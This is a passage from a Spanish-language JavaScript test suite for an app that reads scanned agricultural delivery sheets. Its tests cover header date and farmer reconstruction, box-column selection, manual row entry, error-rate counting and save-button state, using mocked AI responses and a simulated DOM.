    { id: 'cab9', valor: '1', seguro: true, tachado: false },
    { id: 'f1c1', valor: '25', seguro: true, tachado: false },
    { id: 'f1c3', valor: '250', seguro: true, tachado: false }
  ];
  const { env, svc } = crearServicioPrueba({
    urlFetchApp: { fetchAll: () => [crearRespAnthropic(respIa), crearRespAnthropic(respIa)] },
    agricultores: [{ numero: '242', nombre: 'Finca 242', activo: true }]
  });
  const lec = conContextoDePrueba_('EncR2P1', 'ENCARGADO', () => svc.leerHoja(crearDatosEntradaBasicos({
    codigo: 'HTORO-v9',
    campos: camposLeidos,
    filas: [{ fila: 1, producto: 'Rojo GGG', pale: 'EURO', x: [] }]
  })));

  // En el servidor: fecha debe ser '' (nunca 2027-12-20), cab0 y cab6 deben venir dudosos
  assert.strictEqual(lec.cabecera.fecha, '', 'Sin cab0 la fecha debe quedar vacía, nunca corrida');
  assert.strictEqual(lec.campos.cab0.d, true, 'cab0 faltante debe ser dudoso');
  assert.strictEqual(lec.campos.cab6.d, true, 'cab6 faltante debe ser dudoso');

  const dom = crearDomLeerHoja({
    SLBridge: {
      call(fn, id, payload, opts) {
        if (fn === 'apiConfirmarHoja') {
          return Promise.resolve(conContextoDePrueba_('EncR2P1', 'ENCARGADO', () => svc.confirmarHoja(id, payload, opts)));
        }
        return Promise.resolve([]);
      }
    }
  });
  dom.sandbox.window.PLANTILLAS_HOJAS = PLANTILLAS;

  const valsInit = {};
  Object.keys(lec.campos).forEach(k => { valsInit[k] = lec.campos[k].p; });
  const hoja = {
    id_lectura: lec.id_lectura, codigo: 'HTORO-v9', cabecera: lec.cabecera,
    campos: lec.campos, camposMeta: camposLeidos.slice(), valores: valsInit, tocados: {},
    filasLector: [{ fila: 1, producto: 'Rojo GGG', pale: 'EURO', x: [] }],
    filas_tachadas: [], avisos: [], agricultores: { '242': 'Finca 242' }
  };
  dom.SLLeerHoja.renderHojaEnRevision(hoja);

  const getCab = (c) => dom.document.getElementById('lhRevCabecera').findAll(n => n.getAttribute && n.getAttribute('data-cab-campo') === c)[0];
  assert.strictEqual(getCab('fecha').value, '', 'En pantalla la fecha sin cab0 debe estar vacía');
  assert.ok(dom.document.getElementById('lhRevDudas').findAll(n => n.getAttribute && n.getAttribute('data-duda-id') === 'cab0').length === 1);
  assert.ok(dom.document.getElementById('lhRevDudas').findAll(n => n.getAttribute && n.getAttribute('data-duda-id') === 'cab6').length === 1);

  // Persona escribe 2027-01-02 y 242 en Cabecera y guarda
  getCab('fecha').value = '2027-01-02'; getCab('fecha').dispatchEvent('input');
  getCab('agricultor').value = '242'; getCab('agricultor').dispatchEvent('input');
  assert.strictEqual(dom.document.getElementById('btnLhGuardarHoja').disabled, false);

  const rGuard = await dom.SLLeerHoja.confirmarHojaActual(true);
  assert.strictEqual(rGuard.ok, true);
  const guardada = env.repo.getHojasMuelle()[0];
  assert.strictEqual(guardada.fecha, '2027-01-02');
  assert.strictEqual(guardada.agricultor, '242');

  // b) Única excepción de fecha: día y mes completos y las dos del año vacías -> usa el año actual y no marca cab4/cab5 dudosos
  const metasSinAnio = [
    { id: 'cab0', tipo: 'digito', campo: 'fecha', posicion: 0 },
    { id: 'cab1', tipo: 'digito', campo: 'fecha', posicion: 1 },
    { id: 'cab2', tipo: 'digito', campo: 'fecha', posicion: 2 },
    { id: 'cab3', tipo: 'digito', campo: 'fecha', posicion: 3 },
    { id: 'cab6', tipo: 'digito', campo: 'agricultor', posicion: 0 },
    { id: 'cab7', tipo: 'digito', campo: 'agricultor', posicion: 1 },
    { id: 'cab8', tipo: 'digito', campo: 'agricultor', posicion: 2 }
  ];
  const cabExc = nucleo.reconstruirCabeceraHoja_('HTORO-v9', metasSinAnio, { cab0: '1', cab1: '9', cab2: '1', cab3: '2', cab6: '2', cab7: '4', cab8: '2' }, '2026-12-20');
  assert.strictEqual(cabExc.fecha, '2026-12-19', 'Con DDMM completos y año vacío debe usar el año actual');
  assert.strictEqual(cabExc.agricultor, '242');

  // c) Agricultor con hueco en medio o al final -> vacío en reconstruirCabeceraHoja_ (no colapsa a 25 ni 24)
  assert.strictEqual(nucleo.reconstruirCabeceraHoja_('HTORO-v9', [], { cab6: '2', cab7: '', cab8: '5' }, '2026-12-20').agricultor, '');
  assert.strictEqual(nucleo.reconstruirCabeceraHoja_('HTORO-v9', [], { cab6: '2', cab7: '4', cab8: '' }, '2026-12-20').agricultor, '');
});

// 27. Ronda 2 P1 exhaustivo: las 11 plantillas vigentes, quitando una por una cada cifra de cabecera
runTest('27. Ronda 2 (P1 exhaustivo): en las 11 plantillas vigentes, quitar cada cifra de cabecera y escribir el valor guarda exacto', async () => {
  const PLANTILLAS = cargarPlantillasRealesLector();
  let totalCasosProbados = 0;

  for (const cod of PLANTILLAS_VIGENTES_11) {
    const P = PLANTILLAS[cod];
    assert.ok(P && P.campos, `Plantilla ${cod} debe tener .campos`);

    // Construir lista completa de metas de cabecera para esta plantilla
    const cabCompleta = [];
    const valsBase = {};
    const fechaDigs = P.campos.fecha.length === 4 ? ['2', '0', '1', '2'] : ['2', '0', '1', '2', '2', '6'];
    P.campos.fecha.forEach((idx, pos) => {
      cabCompleta.push({ id: 'cab' + idx, tipo: 'digito', campo: 'fecha', posicion: pos });
      valsBase['cab' + idx] = fechaDigs[pos];
    });
    if (Array.isArray(P.campos.agricultor)) {
      ['2', '4', '2'].forEach((d, pos) => {
        const idx = P.campos.agricultor[pos];
        cabCompleta.push({ id: 'cab' + idx, tipo: 'digito', campo: 'agricultor', posicion: pos });
        valsBase['cab' + idx] = d;
      });
    }
    if (Array.isArray(P.campos.hoja)) {
      P.campos.hoja.forEach((idx, pos) => {
        cabCompleta.push({ id: 'cab' + idx, tipo: 'digito', campo: 'hoja', posicion: pos });
        valsBase['cab' + idx] = '1';
      });
    }

    // Buscar la primera columna de cajas real de esta plantilla
    const colCajasIdx = P.cols.findIndex((c, idx) => idx > 0 && /^CAJAS(\s|$)/i.test(c) && !/HECHAS|DESTR/i.test(c));
    const colCajasNom = P.cols[colCajasIdx];
    const filaMeta = { id: 'f1c' + colCajasIdx, tipo: 'cajas', fila: 1, columna: colCajasNom };
    const prodFila1 = P.filas && P.filas[0] && P.filas[0][0] ? P.filas[0][0].t : 'Producto 1';

    // Quitar una por una CADA cifra de la cabecera
    for (const quitado of cabCompleta) {
      totalCasosProbados += 1;
      const camposParciales = cabCompleta.filter(c => c.id !== quitado.id).concat([filaMeta]);
      const iaCampos = camposParciales.map(c => ({
        id: c.id,
        valor: c.id === filaMeta.id ? '15' : valsBase[c.id],
        seguro: true,
        tachado: false
      }));

      const { env, svc } = crearServicioPrueba({
        urlFetchApp: { fetchAll: () => [crearRespAnthropic(iaCampos), crearRespAnthropic(iaCampos)] },
        agricultores: [{ numero: '242', nombre: 'Finca 242', activo: true }, { numero: '357', nombre: 'Finca 357', activo: true }]
      });
      const lec = conContextoDePrueba_('Enc11', 'ENCARGADO', () => svc.leerHoja(crearDatosEntradaBasicos({
        codigo: cod,
        campos: camposParciales,
        filas: [{ fila: 1, producto: prodFila1, pale: 'EURO', x: [] }]
      })));

      const dom = crearDomLeerHoja({
        SLBridge: {
          call(fn, id, payload, opts) {
            if (fn === 'apiConfirmarHoja') {
              return Promise.resolve(conContextoDePrueba_('Enc11', 'ENCARGADO', () => svc.confirmarHoja(id, payload, opts)));
            }
            return Promise.resolve([]);
          }
        }
      });
      dom.sandbox.window.PLANTILLAS_HOJAS = PLANTILLAS;

      const valsInit = {};
      Object.keys(lec.campos).forEach(k => { valsInit[k] = lec.campos[k].p; });
      const hoja = {
        id_lectura: lec.id_lectura, codigo: cod, cabecera: lec.cabecera,
        campos: lec.campos, camposMeta: camposParciales.slice(), valores: valsInit, tocados: {},
        filasLector: [{ fila: 1, producto: prodFila1, pale: 'EURO', x: [] }],
        filas_tachadas: [], avisos: [], agricultores: { '357': 'Finca 357' }
      };
      dom.SLLeerHoja.renderHojaEnRevision(hoja);

      const getCab = (c) => dom.document.getElementById('lhRevCabecera').findAll(n => n.getAttribute && n.getAttribute('data-cab-campo') === c)[0];
      // Escribir un valor objetivo distinto según el grupo quitado y guardar
      let fechaEsperada = '2026-12-20';
      let agEsperado = Array.isArray(P.campos.agricultor) ? '242' : '';
      let hojaEsperada = '1';

      if (quitado.campo === 'fecha') {
        fechaEsperada = '2026-12-19';
        getCab('fecha').value = fechaEsperada;
        getCab('fecha').dispatchEvent('input');
      } else if (quitado.campo === 'agricultor') {
        agEsperado = '357';
        getCab('agricultor').value = agEsperado;
        getCab('agricultor').dispatchEvent('input');
      } else if (quitado.campo === 'hoja') {
        hojaEsperada = '2';
        getCab('hoja').value = hojaEsperada;
        getCab('hoja').dispatchEvent('input');
      }

      const rSave = await dom.SLLeerHoja.confirmarHojaActual(true);
      assert.strictEqual(rSave.ok, true, `${cod} sin ${quitado.id} debe guardar ok`);
      const guard = env.repo.getHojasMuelle()[0];
      assert.strictEqual(guard.fecha, fechaEsperada, `${cod} sin ${quitado.id}: fecha`);
      assert.strictEqual(guard.agricultor, agEsperado, `${cod} sin ${quitado.id}: agricultor`);
      assert.strictEqual(guard.numero_hoja, hojaEsperada, `${cod} sin ${quitado.id}: numero_hoja`);
    }
  }
  assert.ok(totalCasosProbados >= 95, `Debe recorrer todas las cifras de las 11 plantillas (probados ${totalCasosProbados})`);
});

// 28. Ronda 2 P2: Cajas que el lector no ve -> muestra TODAS las columnas de cajas reales de la plantilla y guarda con su nombre
runTest('28. Ronda 2 (P2): fila sin cajas leídas en HTORO-v9 muestra CAJAS MADERA TDA y BLANCA y guarda la columna elegida', async () => {
  const PLANTILLAS = cargarPlantillasRealesLector();
  const { env, svc } = crearServicioPrueba({
    propsInicial: { AGENTE_ACTIVO: 'NO' },
    agricultores: [{ numero: '42', nombre: 'Finca 42', activo: true }]
  });
  const metas = [{ id: 'f1c3', tipo: 'kilos', fila: 1, columna: 'KG BRUTOS' }];
  const lec = conContextoDePrueba_('EncR2P2', 'ENCARGADO', () => svc.leerHoja(crearDatosEntradaBasicos({
    codigo: 'HTORO-v9', campos: metas, filas: [{ fila: 1, producto: 'Rojo GGG', pale: 'EURO', x: [] }]
  })));

  const dom = crearDomLeerHoja({
    SLBridge: {
      call(fn, id, payload, opts) {
        if (fn === 'apiConfirmarHoja') {
          return Promise.resolve(conContextoDePrueba_('EncR2P2', 'ENCARGADO', () => svc.confirmarHoja(id, payload, opts)));
        }
        return Promise.resolve([]);
      }
    }
  });
  dom.sandbox.window.PLANTILLAS_HOJAS = PLANTILLAS;

  const hoja = {
    id_lectura: lec.id_lectura, codigo: 'HTORO-v9',
    cabecera: { fecha: '2026-12-20', agricultor: '42', numero_hoja: '1', sigue: 'NO' },
    campos: lec.campos, camposMeta: metas, valores: { f1c3: '200' }, tocados: {},
    filasLector: [{ fila: 1, producto: 'Rojo GGG', pale: 'EURO', x: [] }],
    filas_tachadas: [], avisos: [], agricultores: { '42': 'Finca 42' }, sin_ia: true
  };
  dom.SLLeerHoja.renderHojaEnRevision(hoja);

  const filasDom = dom.document.getElementById('lhResFilas');
  const inpTda = filasDom.findAll(n => n.getAttribute && n.getAttribute('data-campo-id') === 'f1c1')[0];
  const inpBlanca = filasDom.findAll(n => n.getAttribute && n.getAttribute('data-campo-id') === 'f1c2')[0];
  assert.ok(inpTda && inpBlanca, 'Deben mostrarse ambas columnas de cajas de HTORO-v9 (f1c1 y f1c2)');
  assert.ok(filasDom.textContent.includes('CAJAS MADERA TDA') && filasDom.textContent.includes('CAJAS MADERA BLANCA'));

  // Escribir 35 en CAJAS MADERA BLANCA y guardar
  inpBlanca.value = '35';
  inpBlanca.dispatchEvent('input');
  const rOk = await dom.SLLeerHoja.confirmarHojaActual(true);
  assert.strictEqual(rOk.ok, true);
  const lin = env.repo.getHojasLineas()[0];
  assert.strictEqual(lin.columna, 'CAJAS MADERA BLANCA');
  assert.strictEqual(lin.cajas, 35);
  assert.strictEqual(lin.kilos, 200);
});

// 29. Ronda 2 P3: La medida cuenta lo que el lector no vio (casilla añadida y fila manual = error sin aviso; duda ya vista = 0)
runTest('29. Ronda 2 (P3): casilla añadida no vista y fila manual cuentan como error sin aviso; duda en Para revisar no cuenta', async () => {
  const PLANTILLAS = cargarPlantillasRealesLector();
  const cabMetas = [
    { id: 'cab0', tipo: 'digito', campo: 'fecha', posicion: 0 },
    { id: 'cab1', tipo: 'digito', campo: 'fecha', posicion: 1 },
    { id: 'cab2', tipo: 'digito', campo: 'fecha', posicion: 2 },
    { id: 'cab3', tipo: 'digito', campo: 'fecha', posicion: 3 },
    { id: 'cab4', tipo: 'digito', campo: 'fecha', posicion: 4 },
    { id: 'cab5', tipo: 'digito', campo: 'fecha', posicion: 5 },
    { id: 'cab6', tipo: 'digito', campo: 'agricultor', posicion: 0 },
    { id: 'cab7', tipo: 'digito', campo: 'agricultor', posicion: 1 },
    { id: 'cab8', tipo: 'digito', campo: 'agricultor', posicion: 2 },
    { id: 'cab9', tipo: 'digito', campo: 'hoja', posicion: 0 }
  ];
  // Caso A: lector vio cab0..cab9 y f1c1=20 seguro, pero NO vio f1c2 ni fila 2
  const metasA = cabMetas.concat([{ id: 'f1c1', tipo: 'cajas', fila: 1, columna: 'CAJAS MADERA TDA' }]);
  const iaA = [
    { id: 'cab0', valor: '2', seguro: true, tachado: false }, { id: 'cab1', valor: '0', seguro: true, tachado: false },
    { id: 'cab2', valor: '1', seguro: true, tachado: false }, { id: 'cab3', valor: '2', seguro: true, tachado: false },
    { id: 'cab4', valor: '2', seguro: true, tachado: false }, { id: 'cab5', valor: '6', seguro: true, tachado: false },
    { id: 'cab6', valor: '0', seguro: true, tachado: false }, { id: 'cab7', valor: '4', seguro: true, tachado: false },
    { id: 'cab8', valor: '2', seguro: true, tachado: false }, { id: 'cab9', valor: '1', seguro: true, tachado: false },
    { id: 'f1c1', valor: '20', seguro: true, tachado: false }
  ];
  const { svc } = crearServicioPrueba({
    urlFetchApp: { fetchAll: () => [crearRespAnthropic(iaA), crearRespAnthropic(iaA)] },
    agricultores: [{ numero: '42', nombre: 'Finca 42', activo: true }]
  });
  const lecA = conContextoDePrueba_('EncR2P3', 'ENCARGADO', () => svc.leerHoja(crearDatosEntradaBasicos({
    codigo: 'HTORO-v9', campos: metasA, filas: [{ fila: 1, producto: 'Rojo GGG', pale: 'EURO', x: [] }]
  })));

  const dom = crearDomLeerHoja({
    SLBridge: {
      call(fn, id, payload, opts) {
        if (fn === 'apiConfirmarHoja') {
          return Promise.resolve(conContextoDePrueba_('EncR2P3', 'ENCARGADO', () => svc.confirmarHoja(id, payload, opts)));
        }
        return Promise.resolve([]);
      }
    }
  });
  dom.sandbox.window.PLANTILLAS_HOJAS = PLANTILLAS;

  const valsA = {};
  Object.keys(lecA.campos).forEach(k => { valsA[k] = lecA.campos[k].p; });
  dom.SLLeerHoja.renderHojaEnRevision({
    id_lectura: lecA.id_lectura, codigo: 'HTORO-v9', cabecera: lecA.cabecera,
    campos: lecA.campos, camposMeta: metasA.slice(), valores: valsA, tocados: {},
    filasLector: [{ fila: 1, producto: 'Rojo GGG', pale: 'EURO', x: [] }],
    filas_tachadas: [], avisos: [], agricultores: { '42': 'Finca 42' }
  });

  // Persona añade 15 en f1c2 (CAJAS MADERA BLANCA, no vista) y añade 1 fila a mano
  const inpF1C2 = dom.document.getElementById('lhResFilas').findAll(n => n.getAttribute && n.getAttribute('data-campo-id') === 'f1c2')[0];
  inpF1C2.value = '15'; inpF1C2.dispatchEvent('input');
  dom.document.getElementById('lhAnadirProd').value = 'Rojo GG';
  dom.document.getElementById('lhAnadirCol').value = 'CAJAS MADERA TDA';
  dom.document.getElementById('lhAnadirCajas').value = '10';
  dom.document.getElementById('btnLhConfirmarAnadir').click();

  await dom.SLLeerHoja.confirmarHojaActual(true);
  const resA = conContextoDePrueba_('EncR2P3', 'ENCARGADO', () => svc.resumenLecturas({ dias: 7 }));
  assert.strictEqual(resA.errores_sin_aviso, 2, '1 por casilla f1c2 añadida + 1 por fila manual añadida');
  assert.ok(resA.pct_bien < 100);

  // Caso B: casilla que SÍ salía en Para revisar (cab0 faltante marcada d=true) -> NO cuenta como error sin aviso
  const metasB = metasA.filter(m => m.id !== 'cab0');
  const iaB = iaA.filter(m => m.id !== 'cab0');
  const { svc: svcB } = crearServicioPrueba({
    urlFetchApp: { fetchAll: () => [crearRespAnthropic(iaB), crearRespAnthropic(iaB)] },
    agricultores: [{ numero: '42', nombre: 'Finca 42', activo: true }]
  });
  const lecB = conContextoDePrueba_('EncR2P3', 'ENCARGADO', () => svcB.leerHoja(crearDatosEntradaBasicos({
    codigo: 'HTORO-v9', campos: metasB, filas: [{ fila: 1, producto: 'Rojo GGG', pale: 'EURO', x: [] }]
  })));
  assert.strictEqual(lecB.campos.cab0.d, true);

  const domB = crearDomLeerHoja({
    SLBridge: {
      call(fn, id, payload, opts) {
        if (fn === 'apiConfirmarHoja') {
          return Promise.resolve(conContextoDePrueba_('EncR2P3', 'ENCARGADO', () => svcB.confirmarHoja(id, payload, opts)));
        }
        return Promise.resolve([]);
      }
    }
  });
  domB.sandbox.window.PLANTILLAS_HOJAS = PLANTILLAS;
  const valsB = {};
  Object.keys(lecB.campos).forEach(k => { valsB[k] = lecB.campos[k].p; });
  domB.SLLeerHoja.renderHojaEnRevision({
    id_lectura: lecB.id_lectura, codigo: 'HTORO-v9', cabecera: lecB.cabecera,
    campos: lecB.campos, camposMeta: metasB.slice(), valores: valsB, tocados: {},
    filasLector: [{ fila: 1, producto: 'Rojo GGG', pale: 'EURO', x: [] }],
    filas_tachadas: [], avisos: [], agricultores: { '42': 'Finca 42' }
  });
  const inpDudaCab0 = domB.document.getElementById('lhRevDudas').findAll(n => n.getAttribute && n.getAttribute('data-duda-id') === 'cab0')[0];
  inpDudaCab0.value = '2'; inpDudaCab0.dispatchEvent('input');
  await domB.SLLeerHoja.confirmarHojaActual(true);
  const resB = conContextoDePrueba_('EncR2P3', 'ENCARGADO', () => svcB.resumenLecturas({ dias: 7 }));
  assert.strictEqual(resB.errores_sin_aviso, 0, 'Escribir en una casilla que ya salía en Para revisar no cuenta como error sin aviso');
});

// 30. Ronda 2 P4: CAMBIOS muestra y guarda «Moresco G → Moresco M» en fila, dudas, avisos y HOJAS_LINEAS.producto
runTest('30. Ronda 2 (P4): CAMBIOS muestra y guarda «Moresco G → Moresco M» en fila, dudas, avisos y HOJAS_LINEAS', async () => {
  const PLANTILLAS = cargarPlantillasRealesLector();
  const { env, svc } = crearServicioPrueba({
    propsInicial: { AGENTE_ACTIVO: 'NO' },
    agricultores: [{ numero: '42', nombre: 'Finca 42', activo: true }]
  });
  const metas = [
    { id: 'f1c2', tipo: 'cajas', fila: 1, columna: 'CAJAS USADAS' },
    { id: 'f1c3', tipo: 'cajas', fila: 1, columna: 'CAJAS HECHAS' }
  ];
  const lec = conContextoDePrueba_('EncR2P4', 'ENCARGADO', () => svc.leerHoja(crearDatosEntradaBasicos({
    codigo: 'CAMBIOS-v5', campos: metas, filas: [{ fila: 1, producto: 'Moresco G', x: [] }]
  })));

  let respAviso = null;
  const dom = crearDomLeerHoja({
    SLBridge: {
      call(fn, id, payload, opts) {
        if (fn === 'apiConfirmarHoja') {
          const r = conContextoDePrueba_('EncR2P4', 'ENCARGADO', () => svc.confirmarHoja(id, payload, opts));
          if (r && r.success === false) respAviso = r;
          return Promise.resolve(r);
        }
        return Promise.resolve([]);
      }
    }
  });
  dom.sandbox.window.PLANTILLAS_HOJAS = PLANTILLAS;

  dom.SLLeerHoja.renderHojaEnRevision({
    id_lectura: lec.id_lectura, codigo: 'CAMBIOS-v5',
    cabecera: { fecha: '2026-12-20', agricultor: '', numero_hoja: '1', sigue: 'NO' },
    campos: { f1c2: { a: '0', b: '0', p: '0', d: false }, f1c3: { a: '18', b: '19', p: '18', d: true } },
    camposMeta: metas, valores: { f1c2: '0', f1c3: '18' }, tocados: {},
    filasLector: [{ fila: 1, producto: 'Moresco G', x: [] }],
    filas_tachadas: [], avisos: [], agricultores: { '42': 'Finca 42' }
  });

  // 1) Se ve «Moresco G → Moresco M» en la fila, en «Para revisar» y en «+ Añadir fila»
  assert.ok(dom.document.getElementById('lhResFilas').textContent.includes('Moresco G → Moresco M'));
  assert.ok(dom.document.getElementById('lhRevDudas').textContent.includes('Moresco G → Moresco M'));
  assert.ok(dom.document.getElementById('lhAnadirProd').children.some(o => o.value === 'Moresco G → Moresco M'));

  // 2) Con cajas=0, el aviso/bloqueo del servidor incluye «Moresco G → Moresco M»
  await dom.SLLeerHoja.confirmarHojaActual(false);
  assert.ok(respAviso && respAviso.errores && respAviso.errores[0].includes('Moresco G → Moresco M'));

  // 3) Corregir cajas a 20 y guardar -> HOJAS_LINEAS.producto guarda «Moresco G → Moresco M»
  const inpUs = dom.document.getElementById('lhResFilas').findAll(n => n.getAttribute && n.getAttribute('data-campo-id') === 'f1c2')[0];
  inpUs.value = '20'; inpUs.dispatchEvent('input');
  const rOk = await dom.SLLeerHoja.confirmarHojaActual(true);
  assert.strictEqual(rOk.ok, true);
  assert.strictEqual(env.repo.getHojasLineas()[0].producto, 'Moresco G → Moresco M');
});

// 31. Ronda 2 P5: Filas añadidas a mano piden agricultor (ENTRADA-OTROS/CARGA), día de entrada (CARGA/CAMBIOS), hechas/destrío (CAMBIOS) y palé (entradas)
runTest('31. Ronda 2 (P5): filas añadidas a mano piden y guardan todos los campos propios de cada tipo de hoja', async () => {
  const PLANTILLAS = cargarPlantillasRealesLector();
  const casos = [
    {
      codigo: 'ENTRADA-OTROS-v8',
      llenar(doc) {
        assert.strictEqual(doc.getElementById('lhAnadirAgricultor').classList.contains('sl-hidden'), false);
        assert.strictEqual(doc.getElementById('lhAnadirPale').classList.contains('sl-hidden'), false);
        doc.getElementById('lhAnadirProd').value = 'Primagusto IFCO';
        doc.getElementById('lhAnadirCol').value = 'CAJAS';
        doc.getElementById('lhAnadirCajas').value = '14';
        doc.getElementById('lhAnadirAgricultor').value = '42';
        doc.getElementById('lhAnadirPale').value = 'GRANDE';
      },
      verificar(lin) {
        assert.strictEqual(lin.cajas, 14);
        assert.strictEqual(lin.agricultor, '42');
        assert.strictEqual(lin.pale, 'GRANDE');
      }
    },
    {
      codigo: 'CARGA-H-v8',
      llenar(doc) {
        assert.strictEqual(doc.getElementById('lhAnadirAgricultor').classList.contains('sl-hidden'), false);
        assert.strictEqual(doc.getElementById('lhAnadirFechaEntrada').classList.contains('sl-hidden'), false);
        doc.getElementById('lhAnadirProd').value = '1';
        doc.getElementById('lhAnadirCol').value = 'CAJAS';
        doc.getElementById('lhAnadirCajas').value = '22';
        doc.getElementById('lhAnadirAgricultor').value = '42';
        doc.getElementById('lhAnadirFechaEntrada').value = '18/12';
      },
      verificar(lin) {
        assert.strictEqual(lin.cajas, 22);
        assert.strictEqual(lin.agricultor, '42');
        assert.strictEqual(lin.fecha_entrada, '18/12');
      }
    },
    {
      codigo: 'CAMBIOS-v5',
      llenar(doc) {
        assert.strictEqual(doc.getElementById('lhAnadirFechaEntrada').classList.contains('sl-hidden'), false);
        assert.strictEqual(doc.getElementById('lhAnadirHechas').classList.contains('sl-hidden'), false);
        assert.strictEqual(doc.getElementById('lhAnadirDestrio').classList.contains('sl-hidden'), false);
        doc.getElementById('lhAnadirProd').value = 'Moresco G → Moresco M';
        doc.getElementById('lhAnadirCol').value = 'CAJAS USADAS';
        doc.getElementById('lhAnadirCajas').value = '30';
        doc.getElementById('lhAnadirHechas').value = '27';
        doc.getElementById('lhAnadirDestrio').value = '3';
        doc.getElementById('lhAnadirAgricultor').value = '42';
        doc.getElementById('lhAnadirFechaEntrada').value = '17/12';
      },
      verificar(lin) {
        assert.strictEqual(lin.producto, 'Moresco G → Moresco M');
        assert.strictEqual(lin.cajas, 30);
        assert.strictEqual(lin.cajas_hechas, 27);
        assert.strictEqual(lin.destrio, 3);
        assert.strictEqual(lin.agricultor, '42');
        assert.strictEqual(lin.fecha_entrada, '17/12');
      }
    }
  ];

  for (const caso of casos) {
    const { env, svc } = crearServicioPrueba({
      propsInicial: { AGENTE_ACTIVO: 'NO' },
      agricultores: [{ numero: '42', nombre: 'Finca 42', activo: true }]
    });
    const lec = conContextoDePrueba_('EncR2P5', 'ENCARGADO', () => svc.leerHoja(crearDatosEntradaBasicos({
      codigo: caso.codigo, campos: [{ id: 'f1c1', tipo: 'cajas', fila: 1, columna: 'CAJAS' }], filas: []
    })));
    const dom = crearDomLeerHoja({
      SLBridge: {
        call(fn, id, payload, opts) {
          if (fn === 'apiConfirmarHoja') {
            return Promise.resolve(conContextoDePrueba_('EncR2P5', 'ENCARGADO', () => svc.confirmarHoja(id, payload, opts)));
          }
          return Promise.resolve([]);
        }
      }
    });
    dom.sandbox.window.PLANTILLAS_HOJAS = PLANTILLAS;
    dom.SLLeerHoja.renderHojaEnRevision({
      id_lectura: lec.id_lectura, codigo: caso.codigo,
      cabecera: { fecha: '2026-12-20', agricultor: '', numero_hoja: '1', sigue: 'NO' },
      campos: {}, camposMeta: [], valores: {}, tocados: {},
      filasLector: [], filas_tachadas: [], avisos: [], agricultores: { '42': 'Finca 42' }, sin_ia: true
    });
    caso.llenar(dom.document);
    dom.document.getElementById('btnLhConfirmarAnadir').click();
    const rOk = await dom.SLLeerHoja.confirmarHojaActual(true);
    assert.strictEqual(rOk.ok, true, `${caso.codigo} debe guardar fila añadida a mano`);
    caso.verificar(env.repo.getHojasLineas()[0]);
  }
});

// ============================================================================
// RONDA DE CORRECCIÓN 3 (PUNTOS 1 Y 2 — ENTRANDO POR leerImageData Y leerArchivos)
// ============================================================================

// 32. Ronda 3 P1: btnLhGuardarHoja.disabled en leerImageData y leerArchivos (sin dudas, con dudas, sin_ia, varias hojas, avisos y error)
runTest('32. Ronda 3 (P1): btnLhGuardarHoja se enciende tras leerImageData/leerArchivos en sin dudas, sin_ia, 2ª hoja, avisos y error', async () => {
  const PLANTILLAS = cargarPlantillasRealesLector();
  const cabRecortes = [
    { id: 'cab0', tipo: 'digito', campo: 'fecha', posicion: 0, r: [0, 0, 1, 1] },
    { id: 'cab1', tipo: 'digito', campo: 'fecha', posicion: 1, r: [0, 0, 1, 1] },
    { id: 'cab2', tipo: 'digito', campo: 'fecha', posicion: 2, r: [0, 0, 1, 1] },
    { id: 'cab3', tipo: 'digito', campo: 'fecha', posicion: 3, r: [0, 0, 1, 1] },
    { id: 'cab4', tipo: 'digito', campo: 'fecha', posicion: 4, r: [0, 0, 1, 1] },
    { id: 'cab5', tipo: 'digito', campo: 'fecha', posicion: 5, r: [0, 0, 1, 1] },
    { id: 'cab6', tipo: 'digito', campo: 'agricultor', posicion: 0, r: [0, 0, 1, 1] },
    { id: 'cab7', tipo: 'digito', campo: 'agricultor', posicion: 1, r: [0, 0, 1, 1] },
    { id: 'cab8', tipo: 'digito', campo: 'agricultor', posicion: 2, r: [0, 0, 1, 1] },
    { id: 'cab9', tipo: 'digito', campo: 'hoja', posicion: 0, r: [0, 0, 1, 1] }
  ];
  const camposSinDudas = {
    cab0: { a: '2', b: '2', p: '2', d: false }, cab1: { a: '5', b: '5', p: '5', d: false },
    cab2: { a: '1', b: '1', p: '1', d: false }, cab3: { a: '2', b: '2', p: '2', d: false },
    cab4: { a: '2', b: '2', p: '2', d: false }, cab5: { a: '6', b: '6', p: '6', d: false },
    cab6: { a: '0', b: '0', p: '0', d: false }, cab7: { a: '4', b: '4', p: '4', d: false },
    cab8: { a: '2', b: '2', p: '2', d: false }, cab9: { a: '1', b: '1', p: '1', d: false },
    f1c1: { a: '20', b: '20', p: '20', d: false }
  };

  function prepararDomR3(handlers) {
    let archivoActual = '';
    const dom = crearDomLeerHoja({
      createImageBitmap: (file) => { archivoActual = file.name; return Promise.resolve({ width: 100, height: 100, close: () => {} }); },
      getImageData: () => ({ width: 100, height: 100, data: new Uint8ClampedArray(100 * 100 * 4), _archivo: archivoActual }),
      SLBridge: { call: handlers }
    });
    dom.sandbox.window.PLANTILLAS_HOJAS = PLANTILLAS;
    dom.sandbox.window.jsQR = () => null;
    dom.sandbox.window.LectorHojas = {
      VERSION: 3, K: 3,
      leer(im) {
        return {
          ok: true, codigo: 'HTORO-v9',
          filas: [{ fila: 1, producto: 'Rojo GGG', pale: 'EURO', x: [] }],
          recortes: cabRecortes.concat([{ id: 'f1c1', tipo: 'cajas', fila: 1, columna: 'CAJAS MADERA TDA', r: [0, 0, 1, 1] }]),
          avisos: [], hoja: { width: 100, height: 100, data: new Uint8ClampedArray(16) },
          _archivo: im._archivo
        };
      },
      componerLaminas: () => [{ ancho: 1500, alto: 400, celdas: [] }]
    };
    return dom;
  }

  // a) Hoja sin dudas vía leerImageData -> btnLhGuardarHoja encendido nada más leerla
  const domSinDudas = prepararDomR3((fn) => {
    if (fn === 'apiLeerHoja') {
      return Promise.resolve({
        ok: true, id_lectura: 'LEC-SD', codigo: 'HTORO-v9', campos: camposSinDudas,
        cabecera: { fecha: '2026-12-25', agricultor: '42', numero_hoja: '1', sigue: 'NO' },
        filas_tachadas: [], avisos: [], agricultores: {}, sin_ia: false
      });
    }
    return Promise.resolve({ ok: true, id_hoja: 'H-SD' });
  });
  await domSinDudas.SLLeerHoja.leerImageData({ width: 100, height: 100, data: new Uint8ClampedArray(16) });
  const btnSD = domSinDudas.document.getElementById('btnLhGuardarHoja');
  assert.strictEqual(btnSD.disabled, false, 'Hoja sin dudas debe dejar Guardar hoja encendido nada más leerla');
  assert.strictEqual(btnSD.textContent, 'Guardar hoja');

  // b) Hoja con dudas vía leerImageData -> apagado, y encendido al revisar la última duda
  const camposConDuda = Object.assign({}, camposSinDudas, { f1c1: { a: '20', b: '25', p: '20', d: true } });
  const domConDuda = prepararDomR3((fn) => {
    if (fn === 'apiLeerHoja') {
